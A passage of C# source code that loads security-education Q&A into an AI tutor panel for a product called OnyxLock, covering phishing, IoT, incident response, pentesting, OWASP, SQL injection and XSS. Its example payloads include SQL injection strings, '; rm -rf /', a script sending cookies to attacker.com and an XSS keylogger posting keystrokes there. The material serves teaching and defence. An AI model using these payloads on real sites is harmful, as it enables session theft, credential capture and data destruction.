                "     Cryptographically tied to domain. Cannot be phished. Gold standard.\n\n" +
                "SIM SWAP ATTACK:\n" +
                "• Attacker calls carrier, social engineers them into transferring your number.\n" +
                "• All SMS codes now go to attacker.\n" +
                "• High-profile victims: Jack Dorsey (Twitter CEO), multiple crypto founders.\n" +
                "• Protection: Use authenticator app (not SMS) for 2FA. Add carrier PIN.\n" +
                "  Port freeze on account prevents transfers.");

            // ════════════════════════════════════════════════════════════════
            // ── SECTION 7: SOCIAL ENGINEERING ────────────────────────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("social engineering phishing spear phishing vishing smishing",
                "Social engineering exploits humans rather than technical vulnerabilities.\n\n" +
                "THE PSYCHOLOGY:\n" +
                "• Attackers exploit: Authority, urgency, fear, reciprocity, social proof.\n" +
                "• 'Your account will be suspended in 24 hours' — urgency kills critical thinking.\n" +
                "• Most successful attacks are 90% psychological, 10% technical.\n\n" +
                "PHISHING:\n" +
                "• Mass email campaign with malicious link or attachment.\n" +
                "• Generic: 'Dear Customer, your account...' — broad targeting.\n" +
                "• Low effort, but still claims millions of victims.\n\n" +
                "SPEAR PHISHING:\n" +
                "• Targeted at specific individual using personal research.\n" +
                "• References real information (your company, boss's name, project).\n" +
                "• Far more convincing than generic phishing.\n" +
                "• Responsible for most APT intrusions (nation-state attacks).\n\n" +
                "WHALING:\n" +
                "• Spear phishing targeting C-suite executives.\n" +
                "• High value targets = high effort attacks.\n\n" +
                "VISHING (Voice Phishing):\n" +
                "• Phone calls impersonating IRS, bank, Microsoft support, etc.\n" +
                "• AI voice cloning now enables impersonating known contacts.\n" +
                "• '$700 charge on your Amazon account — press 1' — common format.\n\n" +
                "SMISHING (SMS Phishing):\n" +
                "• 'Your package is held, verify here: [malicious link]'\n" +
                "• 'Bank fraud alert: confirm your identity'\n" +
                "• People click links in texts more readily than emails.\n\n" +
                "PRETEXTING:\n" +
                "• Creating a fabricated scenario (pretext) to extract information.\n" +
                "• Attacker poses as IT support, HR, auditor, vendor.\n" +
                "• 'Hi, this is IT — we need your credentials to reset your email.'\n\n" +
                "BAITING:\n" +
                "• USB drop: Leave USB drives in parking lots. Curious employees plug them in.\n" +
                "• Studies show 45-90% of dropped USBs get plugged in.\n" +
                "• Modern USBs can act as a keyboard and type malicious commands instantly.\n\n" +
                "QUID PRO QUO:\n" +
                "• Offer something valuable in exchange for access/info.\n" +
                "• 'We'll fix your computer issue if you give us remote access.'\n\n" +
                "DEFENDING AGAINST SOCIAL ENGINEERING:\n" +
                "• Verify identity through a SEPARATE communication channel.\n" +
                "• No legitimate company asks for passwords over phone/email.\n" +
                "• Slow down — urgency is an attack signal.\n" +
                "• Security awareness training (Knowbe4, Proofpoint).\n" +
                "• Call back using official numbers — not ones provided by the caller.");

            // ════════════════════════════════════════════════════════════════
            // ── SECTION 8: MOBILE & IoT SECURITY ─────────────────────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("mobile security android iOS phone security",
                "Your phone is your most attacked device. It contains everything.\n\n" +
                "iOS vs ANDROID SECURITY:\n" +
                "• iOS: Walled garden. App Store review process. More controlled.\n" +
                "• Android: More open. Sideloading possible. More attack surface.\n" +
                "• Both can be hacked — iOS via zero-click exploits (Pegasus), Android via sideloading.\n" +
                "• Latest version of either = most secure. Update immediately.\n\n" +
                "PHONE ATTACK VECTORS:\n" +
                "• Malicious apps (especially Android sideloaded apps)\n" +
                "• Fake WiFi networks intercepting traffic\n" +
                "• SS7 attacks (telecoms protocol vulnerabilities)\n" +
                "• SIM swapping\n" +
                "• Charging cable attacks (OMG Cable — looks normal, contains implant)\n" +
                "• Near-field attacks (NFC, Bluetooth)\n" +
                "• Physical access (weak PIN, no encryption)\n\n" +
                "SECURE YOUR PHONE:\n" +
                "• Use 6+ digit PIN or alphanumeric password (not biometric only).\n" +
                "• Enable full disk encryption (default on modern iOS/Android).\n" +
                "• Only install apps from official stores.\n" +
                "• Review app permissions — why does a flashlight need contacts access?\n" +
                "• Disable Bluetooth and NFC when not in use.\n" +
                "• Use Find My / Find My Device + remote wipe enabled.\n" +
                "• VPN when on public WiFi.\n" +
                "• Don't use public charging stations (juice jacking) — use your own charger.\n\n" +
                "HIGH SECURITY:\n" +
                "• GrapheneOS (Android-based, open source): Most secure mobile OS for high-risk individuals.\n" +
                "• Use a dedicated phone for crypto: No personal accounts, minimal apps.\n" +
                "• Never store seed phrases as photos or in any app on your phone.\n\n" +
                "SMS 2FA RISK:\n" +
                "• Your phone number is not secure as 2FA — see SIM swap.\n" +
                "• Use authenticator apps (Aegis on Android, Raivo on iOS) instead.");

            ai.TrainAI("IoT security smart home devices internet of things risks",
                "IoT devices are the most neglected attack surface in most homes and businesses.\n\n" +
                "THE PROBLEM:\n" +
                "• Billions of devices with minimal security: cameras, thermostats, routers, appliances.\n" +
                "• Cheap manufacturers ship with default passwords and never update firmware.\n" +
                "• Many IoT devices run for years without patches.\n" +
                "• One compromised device = foothold into the entire network.\n\n" +
                "REAL ATTACKS:\n" +
                "• Mirai Botnet (2016): 600,000 IoT devices (cameras, routers) DDoSed Dyn DNS.\n" +
                "  Took down Twitter, Netflix, PayPal, Amazon for hours.\n" +
                "• Home cameras accessed remotely by stalkers via default credentials.\n" +
                "• Smart TVs with microphones running outdated Android — permanent backdoors.\n\n" +
                "SECURING IoT:\n" +
                "• Change default credentials IMMEDIATELY on every device.\n" +
                "• Firmware updates: Check manufacturer site, update promptly.\n" +
                "• Network segmentation: Put IoT devices on a SEPARATE WiFi network (VLAN).\n" +
                "  Your smart fridge shouldn't be on the same network as your laptop and crypto wallet.\n" +
                "• Disable features you don't use (UPnP, remote access, Telnet).\n" +
                "• Buy from manufacturers with good update track records.\n" +
                "• Use a router with firewall and traffic inspection (pfSense, Firewalla).\n" +
                "• Shodan regularly indexes exposed home devices — check if yours is visible.\n\n" +
                "HOME ROUTER SECURITY:\n" +
                "• Change admin password (never leave as admin/admin or admin/password).\n" +
                "• Disable remote management.\n" +
                "• Use WPA3 (or WPA2-AES at minimum) — never WEP or WPA1.\n" +
                "• Create a guest network for visitors and IoT devices.\n" +
                "• Update firmware regularly.\n" +
                "• Consider replacing ISP-provided router with your own (more control).");

            // ════════════════════════════════════════════════════════════════
            // ── SECTION 9: INCIDENT RESPONSE ─────────────────────────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("incident response what to do if hacked breach response",
                "Incident response is the structured process of handling a security breach.\n\n" +
                "IR LIFECYCLE (NIST Framework):\n" +
                "1. PREPARATION: Plans, tools, team contacts BEFORE an incident.\n" +
                "2. DETECTION: Identify that an incident occurred and scope it.\n" +
                "3. CONTAINMENT: Stop the spread — isolate affected systems.\n" +
                "4. ERADICATION: Remove the threat from all systems.\n" +
                "5. RECOVERY: Restore systems and operations safely.\n" +
                "6. POST-INCIDENT: Lessons learned. What failed? How to prevent recurrence.\n\n" +
                "IF YOU THINK YOU'VE BEEN HACKED RIGHT NOW:\n" +
                "1. Disconnect from the internet — unplug Ethernet, disable WiFi.\n" +
                "2. Do NOT turn off the machine (may destroy volatile evidence).\n" +
                "3. Document what you observe — screenshots, notes on what's unusual.\n" +
                "4. Change passwords from a DIFFERENT, clean device.\n" +
                "5. Contact your bank if financial accounts may be involved.\n" +
                "6. If business: Invoke your IR plan. Call your IR team or firm.\n\n" +
                "SIGNS YOU'VE BEEN COMPROMISED:\n" +
                "• Unknown processes in Task Manager / Activity Monitor.\n" +
                "• Outbound connections to unknown IPs (use netstat -an).\n" +
                "• Files encrypted / renamed / missing.\n" +
                "• Login alerts from unknown locations.\n" +
                "• Crypto wallet drained or transactions you didn't make.\n" +
                "• Password reset emails you didn't trigger.\n" +
                "• Browser redirects or unexpected popups.\n" +
                "• CPU/RAM unusually high with no clear reason.\n\n" +
                "DIGITAL FORENSICS:\n" +
                "• Preserve evidence: Don't overwrite logs, don't reformat immediately.\n" +
                "• Memory capture: Volatile data (RAM) disappears on power-off.\n" +
                "• Log analysis: Windows Event Logs, syslog, firewall logs tell the story.\n" +
                "• Timeline reconstruction: What happened, in what order, on which systems.\n\n" +
                "PERSONAL ACCOUNT COMPROMISE:\n" +
                "• Check haveibeenpwned.com to see if your email is in known breaches.\n" +
                "• Google 'is [email] in data breach' or use Firefox Monitor.\n" +
                "• Enable breach alerts — notification when new breach includes your email.\n" +
                "• Use unique email aliases per service (SimpleLogin, AnonAddy).");

            ai.TrainAI("penetration testing ethical hacking pen test methodology",
                "Penetration testing is authorized hacking — finding vulnerabilities before attackers do.\n\n" +
                "TYPES OF PEN TESTS:\n" +
                "• Black Box: Tester has no prior knowledge — simulates external attacker.\n" +
                "• White Box: Full access to source code, architecture, credentials.\n" +
                "• Grey Box: Partial knowledge — most realistic for internal threat simulation.\n\n" +
                "SCOPE TYPES:\n" +
                "• Network pen test: External/internal infrastructure.\n" +
                "• Web application: OWASP vulnerabilities in web apps.\n" +
                "• Mobile application: iOS/Android app security.\n" +
                "• Social engineering: Phishing, vishing campaigns.\n" +
                "• Physical: Attempt to gain unauthorized physical access.\n" +
                "• Red team: Full adversary simulation, no holds barred (within scope).\n\n" +
                "METHODOLOGY:\n" +
                "1. Scope & Rules of Engagement: Define what's in/out of scope. Sign contract.\n" +
                "2. Reconnaissance: OSINT, port scanning (nmap), service enumeration.\n" +
                "3. Vulnerability Analysis: Identify weaknesses (Nessus, OpenVAS, Burp Suite).\n" +
                "4. Exploitation: Attempt to exploit findings (Metasploit, manual techniques).\n" +
                "5. Post-Exploitation: What can be done with access? Lateral movement?\n" +
                "6. Reporting: Document findings, severity, exploitation evidence, remediation.\n\n" +
                "KEY TOOLS:\n" +
                "• Kali Linux: Full pentesting OS with 600+ tools.\n" +
                "• Nmap: Port scanning and service enumeration.\n" +
                "• Metasploit: Exploit framework.\n" +
                "• Burp Suite: Web application testing.\n" +
                "• Wireshark: Network traffic analysis.\n" +
                "• Hashcat/John the Ripper: Password cracking.\n" +
                "• BloodHound: Active Directory attack path visualization.\n\n" +
                "CERTIFICATIONS:\n" +
                "• CEH (Certified Ethical Hacker) — entry-level recognition.\n" +
                "• OSCP (Offensive Security Certified Professional) — most respected hands-on cert.\n" +
                "• GPEN, GWAPT (GIAC) — specialized pentesting certs.\n" +
                "• eJPT (eLearnSecurity) — good starting point.\n\n" +
                "BUG BOUNTY:\n" +
                "• Companies pay researchers for responsibly disclosed vulnerabilities.\n" +
                "• Platforms: HackerOne, Bugcrowd, Intigriti.\n" +
                "• Top earners make $500k+/year.\n" +
                "• Great path: Practice on HackTheBox, TryHackMe, then real bug bounties.");

            // ════════════════════════════════════════════════════════════════
            // ── SECTION 10: PRIVACY — ADVANCED ──────────────────────────────
            // ════════════════════════════════════════════════════════════════

            ai.TrainAI("digital privacy how to protect privacy online surveillance",
                "True privacy requires deliberate, layered effort. Here's the complete picture.\n\n" +
                "THE THREAT MODEL:\n" +
                "• Identify WHO you're protecting against and WHY.\n" +
                "• Different threats require different solutions:\n" +
                "  - Data broker snooping → remove yourself from databases\n" +
                "  - ISP surveillance → encrypted DNS + VPN\n" +
                "  - Corporate tracking → browser hardening + ad blocking\n" +
                "  - Government surveillance → much harder — Tor, E2E encryption, air gaps\n\n" +
                "BROWSER PRIVACY:\n" +
                "• Chrome: Extensive Google telemetry. Not private.\n" +
                "• Firefox: Good with hardening. uBlock Origin + Privacy Badger.\n" +
                "• Brave: Built-in ad/tracker blocking. Good default choice.\n" +
                "• Tor Browser: Maximum anonymity. Slow but routes through 3 relays.\n" +
                "• Librewolf: Hardened Firefox. Strong default privacy.\n\n" +
                "SEARCH ENGINES:\n" +
                "• Google: Tracks everything. Builds profile on you.\n" +
                "• DuckDuckGo: No tracking. Reasonable results.\n" +
                "• Startpage: Google results without the tracking.\n" +
                "• Brave Search: Independent index, no tracking.\n\n" +
                "EMAIL PRIVACY:\n" +
                "• Gmail/Outlook: Providers scan content.\n" +
                "• ProtonMail: End-to-end encrypted, Swiss privacy law.\n" +
                "• Tutanota: E2E encrypted, German jurisdiction.\n" +
                "• SimpleLogin / AnonAddy: Email aliases — protect your real address.\n\n" +
                "MESSAGING:\n" +
                "• Signal: Gold standard. E2E encrypted, minimal metadata collection.\n" +
                "• WhatsApp: E2E encrypted content but metadata goes to Meta.\n" +
                "• Telegram: NOT end-to-end by default. Server-side encryption only.\n" +
                "• SMS: No encryption. Readable by your carrier and law enforcement.\n\n" +
                "DATA BROKERS:\n" +
                "• Websites that compile and sell your personal information.\n" +
                "• Spokeo, Whitepages, Intelius, Radaris, BeenVerified.\n" +
                "• Opt out manually (tedious) or use a service: DeleteMe ($129/yr), Kanary.\n\n" +
                "OPSEC MINDSET:\n" +
                "• Privacy is a spectrum, not binary.\n" +
                "• Perfect privacy is impractical. Start with biggest wins.\n" +
                "• Consistent habits matter more than occasional extreme measures.");

            ai.TrainAI("zero trust security model zero trust architecture",
                "Zero Trust is the modern security framework for the era of cloud and remote work.\n\n" +
                "THE OLD MODEL (Castle and Moat):\n" +
                "• Hard perimeter: If you're inside the network, you're trusted.\n" +
                "• Once attackers get through the firewall — they have free run internally.\n" +
                "• Doesn't work when employees are remote and data is in the cloud.\n\n" +
                "ZERO TRUST PRINCIPLE:\n" +
                "'Never trust, always verify.'\n" +
                "• No implicit trust based on network location.\n" +
                "• Every user, device, and request must be verified — every time.\n" +
                "• Assume breach: Operate as if attackers are already inside.\n\n" +
                "ZERO TRUST PILLARS:\n" +
                "1. Identity: Strong authentication. MFA everywhere. PAM for privileged access.\n" +
                "2. Device: Verify device health before granting access. MDM + endpoint compliance.\n" +
                "3. Network: Micro-segmentation. Software-defined perimeters.\n" +
                "4. Application: Application-level access control. Zero-trust network access (ZTNA).\n" +
                "5. Data: Data classification. Encryption at rest and in transit. DLP.\n" +
                "6. Visibility: Log and monitor everything. SIEM + SOC.\n\n" +
                "PRACTICAL IMPLEMENTATION:\n" +
                "• Identity Provider: Okta, Azure AD, Duo.\n" +
                "• ZTNA: Cloudflare Access, Zscaler, Palo Alto Prisma.\n" +
                "• Microsegmentation: Illumio, VMware NSX.\n" +
                "• EDR: CrowdStrike, SentinelOne, Microsoft Defender for Endpoint.\n\n" +
                "RELEVANCE TO ONYXLOCK:\n" +
                "OnyxLock applies zero-trust concepts at the individual level:\n" +
                "• No assumption that the user is authorized — verify with encryption password.\n" +
                "• Intruder detection doesn't trust physical access — still requires authentication.\n" +
                "• USB blocking prevents unauthorized devices regardless of physical proximity.\n" +
                "• Stealth mode operates on assumed breach — adversary already has physical access.");
        }
      

 class OnyxTrainingSecurityAdvanced_FULL
        {
            public static void Load(AIEducatorPanel ai)
            {
                // ════════════════════════════════════════════════════════════════
                // ── SECTION 1: NETWORKING FUNDAMENTALS FOR SECURITY ──────────────
                // ════════════════════════════════════════════════════════════════

                ai.TrainAI("networking fundamentals TCP IP OSI model how networks work",
                    "Understanding networks is essential to understanding attacks and defenses.\n\n" +
                    "OSI MODEL (7 Layers — Every Attack Happens Somewhere Here):\n" +
                    "• Layer 7 — Application: HTTP, HTTPS, DNS, FTP, SMTP, SSH.\n" +
                    "  Attacks: XSS, SQLi, phishing, malicious payloads.\n" +
                    "• Layer 6 — Presentation: Encryption, encoding, compression. SSL/TLS lives here.\n" +
                    "• Layer 5 — Session: Session establishment and management.\n" +
                    "  Attacks: Session hijacking, cookie theft.\n" +
                    "• Layer 4 — Transport: TCP and UDP. Port numbers live here.\n" +
                    "  Attacks: SYN flood, port scanning, TCP hijacking.\n" +
                    "• Layer 3 — Network: IP addressing and routing.\n" +
                    "  Attacks: IP spoofing, ICMP attacks, routing attacks.\n" +
                    "• Layer 2 — Data Link: MAC addresses, switches, ARP.\n" +
                    "  Attacks: ARP poisoning, MAC flooding, VLAN hopping.\n" +
                    "• Layer 1 — Physical: Cables, hardware, signals.\n" +
                    "  Attacks: Physical access, wiretapping, jamming.\n\n" +
                    "TCP/IP IN DEPTH:\n" +
                    "• TCP Three-Way Handshake:\n" +
                    "  SYN → SYN-ACK → ACK (connection established)\n" +
                    "  SYN flood: Send many SYNs without completing handshake. Server runs out of resources.\n" +
                    "• Sequence numbers: Randomized to prevent injection attacks.\n" +
                    "• TCP flags: SYN, ACK, FIN, RST, PSH, URG — all have security implications.\n" +
                    "• UDP: Connectionless. No handshake. Used for DNS, DHCP, VoIP.\n" +
                    "  UDP amplification attacks: Small request → large response → DDoS.\n\n" +
                    "IP ADDRESSING:\n" +
                    "• IPv4: 32-bit. 4 octets. 0.0.0.0 to 255.255.255.255.\n" +
                    "• IPv6: 128-bit. Hexadecimal. fd00::/8 = unique local.\n" +
                    "• RFC 1918 Private ranges: 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16.\n" +
                    "• CIDR notation: 192.168.1.0/24 = 254 hosts (256 - 2 for network/broadcast).\n" +
                    "• Subnetting: /24 = 255.255.255.0, /16 = 255.255.0.0, /8 = 255.0.0.0.\n\n" +
                    "KEY PROTOCOLS:\n" +
                    "• DNS: Domain → IP resolution. UDP port 53. UDP 53 for queries, TCP 53 for zone transfers.\n" +
                    "  DNS poisoning: Feed false records. DNS hijacking: Redirect queries.\n" +
                    "• DHCP: Automatic IP assignment. Rogue DHCP server attack.\n" +
                    "• ARP: IP → MAC resolution. ARP is unauthenticated — trivial to spoof.\n" +
                    "• ICMP: Network testing (ping). ICMP tunneling possible.\n\n" +
                    "FIREWALL TYPES:\n" +
                    "• Packet filtering: Allow/deny based on IP/port rules. Stateless.\n" +
                    "• Stateful: Tracks connection state. Knows if packet is part of established session.\n" +
                    "• Application (Layer 7): Deep packet inspection. Block specific applications.\n" +
                    "• NGFW (Next-Generation): App awareness + IPS + SSL inspection + threat intelligence.\n" +
                    "• WAF (Web Application Firewall): Specifically for HTTP/HTTPS. Protects web apps.");

                ai.TrainAI("network attacks types DDoS MitM sniffing ARP poisoning",
                    "The major network-level attack categories:\n\n" +
                    "DDoS (Distributed Denial of Service):\n" +
                    "• Overwhelm target with traffic from many sources.\n" +
                    "• Volumetric: Flood bandwidth. Gbps of garbage traffic.\n" +
                    "• Protocol: Exploit protocol weaknesses. SYN flood, ICMP flood.\n" +
                    "• Application (Layer 7): HTTP floods — expensive requests that look legitimate.\n" +
                    "• Amplification: Send spoofed requests to DNS/NTP/Memcached servers.\n" +
                    "  Amplification factor: 1 byte request → 100+ bytes of response to victim.\n" +
                    "• Botnet: Millions of compromised devices controlled by C2 (Command & Control) server.\n" +
                    "• Mitigation: Scrubbing centers, anycast routing, rate limiting, Cloudflare/Akamai/AWS Shield.\n\n" +
                    "MAN-IN-THE-MIDDLE (MitM):\n" +
                    "• Attacker positions between two communicating parties.\n" +
                    "• ARP Poisoning: Send fake ARP replies → victim thinks attacker's MAC = default gateway.\n" +
                    "  All traffic routes through attacker. Tools: arpspoof, Ettercap, Bettercap.\n" +
                    "• SSL Stripping: Downgrade HTTPS to HTTP on MitM position. sslstrip tool.\n" +
                    "  Mitigation: HSTS (HTTP Strict Transport Security) headers.\n" +
                    "• SSL Interception: Attacker presents own certificate. User sees warning.\n" +
                    "  Some enterprise proxies do this legitimately (SSL inspection).\n" +
                    "• DNS Spoofing: Respond to DNS queries with malicious IP.\n" +
                    "• BGP Hijacking: Advertise routes to steal traffic at ISP level.\n" +
                    "  Major ISPs and nation-states have done this.\n\n" +
                    "PASSIVE SNIFFING:\n" +
                    "• Capture network traffic passively.\n" +
                    "• Tools: Wireshark (GUI), tcpdump (CLI).\n" +
                    "• Can capture: Unencrypted credentials, HTTP traffic, DNS queries.\n" +
                    "• Modern networks: Switch (not hub) — limits who can see traffic.\n" +
                    "• To sniff on switched network: Needs MitM position or port mirroring.\n" +
                    "• Promiscuous mode: NIC accepts all frames, not just its own.\n\n" +
                    "PORT SCANNING:\n" +
                    "• Discover open services on a host.\n" +
                    "• Nmap: Most popular scanner. nmap -sV -sC -p- target\n" +
                    "  -sS: SYN scan (stealth). -sU: UDP scan. -sV: Version detection. -sC: Default scripts.\n" +
                    "• Response types: Open (SYN-ACK), Closed (RST), Filtered (no response).\n" +
                    "• Masscan: Extremely fast — scan entire internet in under an hour.\n\n" +
                    "WIRELESS ATTACKS:\n" +
                    "• WEP: Completely broken. Can crack in minutes with Aircrack-ng.\n" +
                    "• WPA2: KRACK (Key Reinstallation Attack) — patched for most devices.\n" +
                    "• PMKID attack: Capture single packet, attack offline (no need for handshake).\n" +
                    "• Evil Twin: Create AP with same SSID — users connect to attacker.\n" +
                    "• Deauth attack: Send deauthentication frames → disconnect clients.\n" +
                    "  802.11w (Protected Management Frames) mitigates this.\n" +
                    "• WPS vulnerabilities: WPS PIN 8 digits but effectively 11,000 combinations — brute forceable.\n" +
                    "  Disable WPS.\n" +
                    "• Bluetooth: BLESA, BlueBorne — various Bluetooth vulnerabilities. Keep updated.");

                // ════════════════════════════════════════════════════════════════
                // ── SECTION 2: WEB APPLICATION SECURITY ──────────────────────────
                // ════════════════════════════════════════════════════════════════

                ai.TrainAI("OWASP top 10 web application security vulnerabilities",
                    "OWASP Top 10 — The most critical web application security risks:\n\n" +
                    "A01: BROKEN ACCESS CONTROL (2021 #1):\n" +
                    "• Users can access resources they shouldn't.\n" +
                    "• Horizontal privilege escalation: Access other users' data.\n" +
                    "• Vertical privilege escalation: Access admin functionality as normal user.\n" +
                    "• IDOR (Insecure Direct Object Reference): Change ID in URL to access other records.\n" +
                    "  /api/user/123 → /api/user/124 = another user's data.\n" +
                    "• Fix: Server-side authorization checks on every request. Never trust client.\n\n" +
                    "A02: CRYPTOGRAPHIC FAILURES:\n" +
                    "• Weak encryption, no encryption of sensitive data.\n" +
                    "• MD5/SHA1 for passwords: Broken. Use bcrypt, Argon2, scrypt.\n" +
                    "• Cleartext transmission: Sensitive data over HTTP.\n" +
                    "• Hardcoded keys: Encryption keys in source code.\n" +
                    "• Fix: TLS everywhere. Strong algorithms. Proper key management. Hash passwords.\n\n" +
                    "A03: INJECTION:\n" +
                    "• SQL Injection: Malicious SQL in user input executes on database.\n" +
                    "  ' OR '1'='1 — classic bypass.\n" +
                    "  Fix: Parameterized queries/prepared statements. Never string-concatenate SQL.\n" +
                    "• Command Injection: OS commands in input. ; rm -rf /\n" +
                    "• LDAP Injection: Manipulate LDAP queries.\n" +
                    "• NoSQL Injection: MongoDB, etc. Different syntax, same concept.\n\n" +
                    "A04: INSECURE DESIGN:\n" +
                    "• Security not considered in architecture phase.\n" +
                    "• Missing threat modeling. No rate limiting. Business logic flaws.\n" +
                    "• Fix: Security by design. Threat model early. Security champions in dev teams.\n\n" +
                    "A05: SECURITY MISCONFIGURATION:\n" +
                    "• Default credentials (admin:admin, admin:password).\n" +
                    "• Unnecessary features enabled, verbose error messages, directory listing.\n" +
                    "• S3 bucket public: Countless data breaches from misconfigured cloud storage.\n" +
                    "• Debug mode in production. Sample applications deployed.\n" +
                    "• Fix: Hardening guides. IaC with security defaults. Regular configuration audits.\n\n" +
                    "A06: VULNERABLE AND OUTDATED COMPONENTS:\n" +
                    "• Using libraries with known CVEs.\n" +
                    "• Log4Shell (CVE-2021-44228): Log4j vulnerability — affected millions of apps.\n" +
                    "• No inventory of dependencies. No patch process.\n" +
                    "• Fix: SCA (Software Composition Analysis) tools. Dependency track. Regular patching.\n\n" +
                    "A07: IDENTIFICATION AND AUTHENTICATION FAILURES:\n" +
                    "• Weak passwords allowed. No MFA. Session IDs in URLs.\n" +
                    "• Session not invalidated on logout. Credentials stored in plaintext.\n" +
                    "• Default credentials not changed. No account lockout.\n" +
                    "• Fix: MFA. Strong password policy. Secure session management. Account lockout.\n\n" +
                    "A08: SOFTWARE AND DATA INTEGRITY FAILURES:\n" +
                    "• CI/CD pipeline compromise. Insecure deserialization.\n" +
                    "• SolarWinds attack: Supply chain compromise via update mechanism.\n" +
                    "• Fix: Signed releases. Integrity verification. Secure CI/CD. SBOM.\n\n" +
                    "A09: SECURITY LOGGING AND MONITORING FAILURES:\n" +
                    "• No logging of security events. Logs not monitored. No alerting.\n" +
                    "• Average breach detected after 277 days (IBM report).\n" +
                    "• Fix: Comprehensive logging. SIEM. Alerting on anomalies. Incident response plan.\n\n" +
                    "A10: SERVER-SIDE REQUEST FORGERY (SSRF):\n" +
                    "• Force server to make requests to internal/external resources.\n" +
                    "• Access cloud metadata APIs: AWS 169.254.169.254 → get IAM credentials.\n" +
                    "• Probe internal network. Access services only reachable internally.\n" +
                    "• Fix: Allowlist valid URLs. Block metadata IPs. No raw URL input to HTTP clients.");

                ai.TrainAI("SQL injection attack defense how SQLi works examples",
                    "SQL Injection — one of the most destructive web vulnerabilities:\n\n" +
                    "HOW IT WORKS:\n" +
                    "• Application builds SQL query using unsanitized user input.\n" +
                    "• Attacker inserts SQL syntax that changes query logic.\n\n" +
                    "CLASSIC EXAMPLE:\n" +
                    "• Query: SELECT * FROM users WHERE username='$user' AND password='$pass'\n" +
                    "• Normal input: user=alice, pass=secret123\n" +
                    "  Query: SELECT * FROM users WHERE username='alice' AND password='secret123'\n" +
                    "• Attack input: user=admin'-- pass=anything\n" +
                    "  Query: SELECT * FROM users WHERE username='admin'--' AND password='anything'\n" +
                    "  Comment (--) makes everything after it ignored. Logs in as admin, no password.\n\n" +
                    "TYPES OF SQL INJECTION:\n\n" +
                    "Error-Based:\n" +
                    "• Trigger database errors that reveal information.\n" +
                    "• input: ' → Database error reveals table/column names.\n\n" +
                    "Union-Based:\n" +
                    "• Use UNION to append additional SELECT statement.\n" +
                    "• ' UNION SELECT username,password,3 FROM users--\n" +
                    "• Returns data from different table in same response.\n\n" +
                    "Blind (Boolean):\n" +
                    "• Application returns no error. Infer by true/false response differences.\n" +
                    "• ' AND 1=1-- (true condition → normal response)\n" +
                    "• ' AND 1=2-- (false condition → different/empty response)\n" +
                    "• Extract data one bit at a time.\n\n" +
                    "Time-Based Blind:\n" +
                    "• No visible response difference. Use time delays.\n" +
                    "• '; IF (1=1) WAITFOR DELAY '0:0:5'-- (SQL Server)\n" +
                    "  If response takes 5 seconds, condition was true.\n" +
                    "• Extremely slow but works when nothing else does.\n\n" +
                    "Out-of-Band:\n" +
                    "• Exfiltrate data via DNS or HTTP requests to attacker-controlled server.\n" +
                    "• Useful when blind techniques are too slow.\n\n" +
                    "AUTOMATION:\n" +
                    "• SQLMap: Automated SQLi detection and exploitation.\n" +
                    "  sqlmap -u 'https://target.com/page?id=1' --dbs\n" +
                    "  Can: Enumerate DBs, tables, data. Read/write files. OS shell (sometimes).\n\n" +
                    "WHAT ATTACKERS DO WITH SQLi:\n" +
                    "• Dump entire database: Usernames, emails, password hashes.\n" +
                    "• Bypass authentication.\n" +
                    "• Read system files (if privilege allows).\n" +
                    "• Write files to server (potential webshell).\n" +
                    "• OS command execution (xp_cmdshell in MSSQL with high privileges).\n\n" +
                    "DEFENSES:\n" +
                    "• Parameterized queries (ONLY true defense):\n" +
                    "  C#: cmd.Parameters.AddWithValue('@user', username);\n" +
                    "  Java: PreparedStatement ps = conn.prepareStatement('SELECT * FROM users WHERE id = ?');\n" +
                    "  Python: cursor.execute('SELECT * FROM users WHERE id = %s', (user_id,))\n" +
                    "• ORMs: Entity Framework, Hibernate — parameterized by default.\n" +
                    "• Input validation: Whitelist allowed characters (but not a substitute for parameterization).\n" +
                    "• WAF: Can block common SQLi patterns (not foolproof, bypass possible).\n" +
                    "• Least privilege DB accounts: App user shouldn't have DROP TABLE or xp_cmdshell.\n" +
                    "• Error handling: Don't expose database errors to users.");

                ai.TrainAI("XSS cross site scripting attack types defense",
                    "Cross-Site Scripting (XSS) — injecting scripts into web pages viewed by others:\n\n" +
                    "WHAT IS XSS:\n" +
                    "• Attacker injects malicious JavaScript into a web page.\n" +
                    "• Script runs in victim's browser, with victim's session context.\n" +
                    "• Impact: Cookie theft, session hijacking, credential harvesting, defacement.\n\n" +
                    "THREE TYPES:\n\n" +
                    "1. REFLECTED XSS:\n" +
                    "• Payload in URL/input, reflected back in response immediately.\n" +
                    "• URL: https://site.com/search?q=<script>alert('XSS')</script>\n" +
                    "• Not stored. Victim must click malicious link.\n" +
                    "• Impact: Lower (requires social engineering). But still serious.\n\n" +
                    "2. STORED (Persistent) XSS:\n" +
                    "• Payload saved to server (database, log file, etc.).\n" +
                    "• Every user who views that content runs the script.\n" +
                    "• Example: Forum post with malicious script. Everyone who reads the thread is affected.\n" +
                    "• Highest impact. Can persist for months.\n\n" +
                    "3. DOM-BASED XSS:\n" +
                    "• Vulnerability in client-side JavaScript itself.\n" +
                    "• Payload never hits the server — processed entirely in browser's DOM.\n" +
                    "• Example: document.getElementById('field').innerHTML = location.hash.slice(1)\n" +
                    "  URL: https://site.com/#<img src=x onerror=alert(1)>\n" +
                    "• WAF often can't detect (payload not in server-side code).\n\n" +
                    "COMMON PAYLOADS:\n" +
                    "• <script>alert(1)</script> — Basic test\n" +
                    "• <img src=x onerror=alert(1)> — HTML tag event handler\n" +
                    "• <svg onload=alert(1)> — SVG element\n" +
                    "• javascript:alert(1) — Protocol handler\n" +
                    "• <body onload=alert(1)> — Body event\n" +
                    "• Filter bypass: <ScRiPt>, <script/xss>, encoding tricks\n\n" +
                    "COOKIE STEALING:\n" +
                    "• <script>document.location='https://attacker.com/?c='+document.cookie</script>\n" +
                    "• Sends victim's session cookie to attacker. Attacker can impersonate victim.\n" +
                    "• HttpOnly cookie flag: Prevents JavaScript from accessing cookie.\n" +
                    "  This is why HttpOnly is critical — mitigates XSS cookie theft.\n\n" +
                    "KEYLOGGERS VIA XSS:\n" +
                    "• document.addEventListener('keypress', function(e) {\n" +
                    "    fetch('https://attacker.com/?k='+e.key) })\n" +
                    "• Captures passwords entered on the page.\n\n" +
                    "DEFENSES:\n" +
                    "• Output encoding: Encode user data before inserting into HTML.\n" +
                    "  HTML encode: & → &amp; < → &lt; > → &gt; ' → &#x27; ' → &#x27;\n" +
